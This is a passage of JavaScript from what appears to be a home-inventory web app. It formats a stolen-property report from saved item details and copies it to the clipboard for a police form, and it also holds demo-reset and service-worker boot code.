  const txt = [`STOLEN PROPERTY REPORT`, `Owner: ${r.name}`, `Contact: ${r.contact}`, `When: ${r.when}`, `Where: ${r.where}`, `Police report #: ${r.caseNo}`, '',
    ...items.map((it, n) => [`#${n + 1} ${it.name} (${cat(it.cat).label})`, it.make || it.model ? `  Make/model: ${[it.make, it.model].filter(Boolean).join(' ')}` : '', it.serial ? `  Serial: ${it.serial}` : '', it.imei ? `  IMEI: ${it.imei}` : '', it.vin ? `  VIN: ${it.vin}` : '', it.plate ? `  Plate: ${it.plate}` : '', it.color ? `  Color: ${it.color}` : '', it.marks ? `  Marks: ${it.marks}` : '', it.value ? `  Value: ${money(it.value)}` : ''].filter(Boolean).join('\n')),
    '', `Total value: ${money(items.reduce((a, i) => a + (+i.value || 0), 0))}`].join('\n');
  (navigator.clipboard?.writeText(txt) || Promise.reject()).then(() => toast('Report copied. Paste it into an email or online police form.')).catch(() => toast('Copy not allowed here. Use Print instead.'));
});

/* ---------- demo controls ---------- */
$('#startFresh').addEventListener('click', () => { if (confirm('Clear the demo data and start with an empty vault?')) { S = blankState(); save(); go('home'); toast('Fresh start. Add your phone first.'); } });

/* ---------- boot ---------- */
go(location.hash.slice(1) || 'home', false);
if ('serviceWorker' in navigator && location.protocol === 'https:') navigator.serviceWorker.register('sw.js').catch(() => {});
})();
